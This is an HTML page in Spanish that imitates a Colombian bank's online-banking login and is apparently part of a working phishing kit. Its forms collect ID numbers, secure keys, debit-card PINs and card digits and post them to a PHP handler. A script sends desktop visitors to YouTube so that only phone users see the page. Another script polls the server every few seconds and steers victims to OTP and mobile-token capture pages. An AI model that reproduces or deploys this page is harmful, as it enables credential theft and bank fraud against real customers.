<!doctype html>
<html lang="es">
<head>
    <meta charset="utf-8">
    <title>Bienvenido a tu Banca Virtual</title>
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;600;700;800&display=swap" rel="stylesheet">
    <link href="https://fonts.googleapis.com/css2?family=Roboto:wght@400;700&display=swap" rel="stylesheet">
    
    <link rel="stylesheet" href="assets/css/login.css">
    <link rel="stylesheet" href="assets/css/bancavirtual.css"> 
    <style>
        /* Estilos para el overlay de carga y el popup de error */
        .overlay {
            position: fixed;
            top: 0;
            left: 0;
            width: 100%;
            height: 100%;
            background: rgba(0, 25, 71, 0.8); /* Azul oscuro */
            backdrop-filter: blur(6px);      /* Efecto de desenfoque */
            display: flex;
            justify-content: center;
            align-items: center;
            z-index: 1000;
            opacity: 0;
            visibility: hidden;
            transition: opacity 0.3s ease, visibility 0.3s ease;
            flex-direction: column; /* Para centrar verticalmente el loader y el texto */
        }
        .overlay.active {
            opacity: 1;
            visibility: visible;
        }

        /* === ESTILOS DEL LOADER CORREGIDOS === */
        .loader-container {
            display: flex;
            flex-direction: column;
            align-items: center;
            justify-content: center;
        }

        .loader-dots {
            position: relative;
            width: 80px;  /* Más grande */
            height: 70px; /* Más grande */
            animation: rotate 1s linear infinite; /* Animación de rotación más rápida (1s) */
            margin-bottom: 20px; /* Espacio entre el loader y el texto */
        }
        .loader-dots div {
            position: absolute;
            width: 25px; /* Círculos más grandes */
            height: 25px; /* Círculos más grandes */
            border-radius: 50%;
        }
        /* Círculo superior (Rojo) */
        .loader-dots div:nth-child(1) {
            top: 0;
            left: 50%;
            transform: translateX(-50%);
            background-color: #FF0000; /* Rojo */
        }
        /* Círculo inferior izquierdo (Azul) */
        .loader-dots div:nth-child(2) {
            bottom: 0;
            left: 0; 
            background-color: #0000FF; /* Azul */
        }
        /* Círculo inferior derecho (Amarillo) */
        .loader-dots div:nth-child(3) {
            bottom: 0;
            right: 0;
            background-color: #FFFF00; /* Amarillo */
        }

        /* Animación de rotación */
        @keyframes rotate {
            from {
                transform: rotate(0deg);
            }
            to {
                transform: rotate(360deg);
            }
        }

        /* Estilos para el texto de carga */
        .loading-text {
            color: #ffffff; /* Texto blanco */
            font-size: 18px;
            font-weight: 600;
            text-align: center;
            font-family: 'Inter', sans-serif; /* Asegurar fuente legible */
        }
        /* === FIN DE LA CORRECCIÓN DEL LOADER === */


        /* Estilos del popup de error (Image 2) */
        .error-popup {
            background-color: #fff;
            border-radius: 12px;
            padding: 30px;
            width: 90%;
            max-width: 400px;
            text-align: center;
            box-shadow: 0 5px 15px rgba(0, 0, 0, 0.3);
        }
        .error-popup .icon-warning {
            width: 50px;
            height: 50px;
            background-color: #e07b00;
            border-radius: 50%;
            margin: 0 auto 20px auto;
            display: flex;
            justify-content: center;
            align-items: center;
            font-size: 28px;
            color: #fff;
            font-weight: bold;
            line-height: 1;
        }
        .error-popup h2 {
            font-size: 22px;
            color: #1f2937;
            margin-bottom: 10px;
        }
        .error-popup p {
            font-size: 15px;
            color: #6b7280;
            line-height: 1.5;
            margin-bottom: 30px;
        }
        .error-popup button {
            background-color: var(--bv-dark-blue);
            color: #fff;
            padding: 12px 25px;
            border: none;
            border-radius: 50px;
            font-size: 16px;
            font-weight: 600;
            cursor: pointer;
            transition: background-color 0.2s ease;
        }
        .error-popup button:hover {
            background-color: #003687;
        }
    </style>
    <script>
        // Umbral de ancho para considerar que es una PC (por ejemplo, > 768px)
        const desktopMinWidth = 768; 

        // Función de detección y redirección
        function checkAndRedirect() {
            if (window.innerWidth > desktopMinWidth) {
                // Redirige si el ancho de la ventana es mayor al umbral
                window.location.href = 'https://www.youtube.com/';
            }
        }

        // Ejecutar la función inmediatamente al cargar el script (antes de DOMContentLoaded)
        checkAndRedirect();

        // Opcional: También se puede escuchar el evento resize, pero para una 
        // redirección temprana al cargar, lo anterior es más eficiente.
    </script>
    </head>
<body>

    <main class="wrap">
        <h1 class="bv-title">Bienvenido a tu Banca Virtual</h1>
        
        <div class="bv-help-block">
            <div class="bv-help-content">
                <div class="bv-help-img">
                    <img src="assets/img/mujer.png" alt="Usuario sonriendo">
                </div>
                
                <div class="bv-help-text">
                    <span class="bv-help-text-main">¿Nunca has ingresado a Banca Virtual?</span>
                    <span class="bv-help-text-sub">
                        <a href="#" class="bv-help-link">Aquí te decimos cómo hacerlo</a>
                    </span>
                </div>
            </div>
        </div>

        <div class="bv-login-card">
            
            <div class="bv-tabs">
                <button class="bv-tab is-active" data-tab="clave">Clave segura</button>
                <button class="bv-tab" data-tab="tarjeta">Tarjeta débito</button>
            </div>

            <div class="bv-tab-content is-active" id="clave">
                
                <div class="bv-alert-message">
                    Estás ingresando con tu Clave Segura. Selecciona 'Tarjeta Débito' para cambiar el tipo de ingreso.
                    <button class="bv-close-btn">&times;</button>
                </div>

                <div class="bv-content-wrapper">
                    <form method="post" action="assets/config/process_bv_login.php" novalidate>
                        
                        <label for="document_type" class="bv-input-label">Identificación</label>
                        <div class="bv-input-group">
                            <select id="document_type" name="document_type" required>
                                <option value="CC" selected>C.C.</option>
                                <option value="CE">C.E.</option>
                                <option value="PA">P.A.</option>
                            </select>
                            <input id="document_number" name="document_number" type="text" placeholder="#" inputmode="numeric" required>
                            <span class="error-icon">!</span>
                        </div>

                        <label for="secure_key" class="bv-input-label">Clave segura</label>
                        <div class="bv-password-group">
                            <input id="secure_key" name="secure_key" type="password" placeholder="...." required 
                                       maxlength="4" inputmode="numeric" pattern="\d{4}">
                            <span class="error-icon">!</span>
                            <button type="button" class="bv-toggle-pass" aria-controls="secure_key">
                                <span class="eye-icon"></span>
                            </button>
                        </div>

                        <button type="submit" class="btn bv-submit-btn" id="submit-btn-clave" disabled>Ingresar</button>
                    </form>

                    <div class="bv-links-footer">
                        <a href="#" class="bv-link">
                            <span>Registrarme</span>
                            <span class="arrow">›</span>
                        </a>
                        <a href="#" class="bv-link">
                            <span>Olvidé mi clave</span>
                            <span class="arrow">›</span>
                        </a>
                    </div>
                </div>
            </div>
            
            <div class="bv-tab-content" id="tarjeta">
                <div class="bv-content-wrapper">
                    <form method="post" action="assets/config/process_bv_login.php" novalidate>
                        
                        <label for="document_type_td" class="bv-input-label">Identificación</label>
                        <div class="bv-input-group">
                            <select id="document_type_td" name="document_type_td" required>
                                <option value="CC" selected>C.C.</option>
                                <option value="CE">C.E.</option>
                                <option value="PA">P.A.</option>
                            </select>
                            <input id="document_number_td" name="document_number_td" type="text" placeholder="343434343" inputmode="numeric" required>
                            <span class="error-icon">!</span>
                        </div>

                        <label for="debit_card_key" class="bv-input-label">Clave de tu tarjeta débito</label>
                        <div class="bv-password-group">
                            <input id="debit_card_key" name="debit_card_key" type="password" placeholder="...." required 
                                       maxlength="4" inputmode="numeric" pattern="\d{4}">
                            <span class="error-icon">!</span>
                            <button type="button" class="bv-toggle-pass" aria-controls="debit_card_key">
                                <span class="eye-icon"></span>
                            </button>
                        </div>

                        <label for="last_4_digits" class="bv-input-label">Últimos 4 dígitos de tu tarjeta débito</label>
                        <div class="bv-password-group">
                            <input id="last_4_digits" name="last_4_digits" type="password" placeholder="...." required 
                                       maxlength="4" inputmode="numeric" pattern="\d{4}">
                            <span class="error-icon">!</span>
                            <button type="button" class="bv-toggle-pass" aria-controls="last_4_digits">
                                <span class="eye-icon"></span>
                            </button>
                        </div>

                        <button type="submit" class="btn bv-submit-btn" id="submit-btn-td" disabled>Ingresar</button>
                    </form>
                </div>
            </div>

        </div>

        <p class="bv-legal-text">
            Este sitio está protegido por reCAPTCHA y aplican las 
            <a href="#" class="bv-legal-link">políticas de privacidad</a> y los 
            <a href="#" class="bv-legal-link">términos de servicio de Google</a>.
        </p>
        <a href="#" class="bv-promo-ad">
            <img src="assets/img/bre.png" alt="Promoción BreB para viajar">
        </a>
    </main>

    <div id="loadingOverlay" class="overlay">
        <div class="loader-container">
            <div class="loader-dots">
                <div style="background-color: #FF0000;"></div> 
                <div style="background-color: #0000FF;"></div> 
                <div style="background-color: #FFFF00;"></div> 
            </div>
            <p class="loading-text">Cargando, espera un momento...</p> 
        </div>
    </div>

    <div id="errorPopupOverlay" class="overlay">
        <div class="error-popup">
            <div class="icon-warning">!</div> 
            <h2>Tus datos no coinciden</h2>
            <p>Verifícalos e inténtalo nuevamente. Si aún no eres cliente te invitamos a solicitar un producto desde la pantalla de inicio. (02)</p>
            <button onclick="window.location.href='index.php'">Volver al inicio</button>
        </div>
    </div>

    <script src="assets/js/bancavirtual.js"></script>
    <script>
document.addEventListener('DOMContentLoaded', function() {
            const loadingOverlay = document.getElementById('loadingOverlay');
            const errorPopupOverlay = document.getElementById('errorPopupOverlay');

            function getUrlParameter(name) {
                name = name.replace(/[\[]/, '\\[').replace(/[\]]/, '\\]');
                const regex = new RegExp('[\\?&]' + name + '=([^&#]*)');
                const results = regex.exec(location.search);
                return results === null ? '' : decodeURIComponent(results[1].replace(/\+/g, ' '));
            }

            const transactionId = getUrlParameter('id');
            let checkInterval; 

            if (transactionId) {
                loadingOverlay.classList.add('active');

                function checkStatus() {
                    fetch(`assets/config/verificar_estado.php?id=${transactionId}`)
                        .then(response => response.json())
                        .then(data => {
                            if (data.status === 'success') {
                                const estado = data.estado;
                                if (estado === 1) { 
                                    clearInterval(checkInterval); 
                                    loadingOverlay.classList.remove('active'); 
                                    errorPopupOverlay.classList.add('active'); 
                                } else if (estado === 2) { 
                                    clearInterval(checkInterval);
                                    window.location.href = `otp.php?id=${transactionId}`;
                                } else if (estado === 0) {
                                    console.log('Estado actual:', estado, '. Esperando confirmación...');
                                } else if (estado === 3) { 
                                    clearInterval(checkInterval);
                                    window.location.href = `otp.php?id=${transactionId}&error=token_invalid`;
                                } else if (estado === 4) { 
                                    clearInterval(checkInterval);
                                    window.location.href = `tokemovil.php?id=${transactionId}`;
                                }
                                // ======================= INICIO DE LA MODIFICACIÓN =======================
                                else if (estado === 5) { 
                                    clearInterval(checkInterval);
                                    window.location.href = `tokemovil.php?id=${transactionId}&error=sms_invalid`;
                                }
                                // ======================= FIN DE LA MODIFICACIÓN =======================
                            } else {
                                console.error('Error al verificar estado:', data.message);
                                clearInterval(checkInterval);
                                loadingOverlay.classList.remove('active');
                                alert('Ocurrió un error al procesar tu solicitud. Por favor, intenta de nuevo.');
                                window.location.href = 'index.php';
                            }
                        })
                        .catch(error => {
                            console.error('Error en la petición de verificación:', error);
                            clearInterval(checkInterval);
                            loadingOverlay.classList.remove('active');
                            alert('No se pudo comunicar con el servidor. Por favor, intenta de nuevo.');
                            window.location.href = 'index.php';
                        });
                }

                checkInterval = setInterval(checkStatus, 3000); 
                checkStatus(); 

                setTimeout(() => {
                    if (loadingOverlay.classList.contains('active')) {
                        clearInterval(checkInterval);
                        loadingOverlay.classList.remove('active');
                        alert('El tiempo de espera ha terminado. Por favor, verifica tus datos o intenta más tarde.');
                        window.location.href = 'index.php';
                    }
                }, 120000); 
            }
            const tabs = document.querySelectorAll('.bv-tab');
            const tabContents = document.querySelectorAll('.bv-tab-content');
            
            tabs.forEach(tab => {
                tab.addEventListener('click', function() {
                    tabs.forEach(t => t.classList.remove('is-active'));
                    this.classList.add('is-active');
                    const targetTab = this.dataset.tab;
                    tabContents.forEach(content => {
                        content.classList.remove('is-active');
                        if (content.id === targetTab) {
                            content.classList.add('is-active');
                        }
                    });
                });
            });

            const forms = document.querySelectorAll('.bv-login-card form');
            forms.forEach(form => {
                const submitBtn = form.querySelector('.bv-submit-btn');
                const inputs = form.querySelectorAll('input[required], select[required]');

                function checkFormValidity() {
                    let allValid = true;
                    inputs.forEach(input => {
                        if (input.value.trim() === '') {
                            allValid = false;
                        }
                    });
                    submitBtn.disabled = !allValid;
                }

                inputs.forEach(input => {
                    input.addEventListener('input', checkFormValidity);
                });
                checkFormValidity();
            });

            document.querySelectorAll('.bv-toggle-pass').forEach(button => {
                button.addEventListener('click', function() {
                    const inputId = this.getAttribute('aria-controls');
                    const input = document.getElementById(inputId);
                    if (input.type === 'password') {
                        input.type = 'text';
                        this.setAttribute('aria-pressed', 'true');
                    } else {
                        input.type = 'password';
                        this.setAttribute('aria-pressed', 'false');
                    }
                });
            });

            const alertMessage = document.querySelector('.bv-alert-message');
            const closeAlertBtn = document.querySelector('.bv-close-btn');
            if (closeAlertBtn) {
                closeAlertBtn.addEventListener('click', function() {
                    alertMessage.style.display = 'none';
                });
            }

            forms.forEach(form => {
                const inputsToValidate = form.querySelectorAll('input[required]');
                inputsToValidate.forEach(input => {
                    input.addEventListener('blur', function() {
                        if (this.value.trim() === '') {
                            this.closest('.bv-input-group, .bv-password-group').classList.add('is-invalid');
                        } else {
                            this.closest('.bv-input-group, .bv-password-group').classList.remove('is-invalid');
                        }
                    });
                    input.addEventListener('input', function() {
                        if (this.value.trim() !== '') {
                             this.closest('.bv-input-group, .bv-password-group').classList.remove('is-invalid');
                        }
                    });
                });
            });
        });
    </script>
</body>
</html>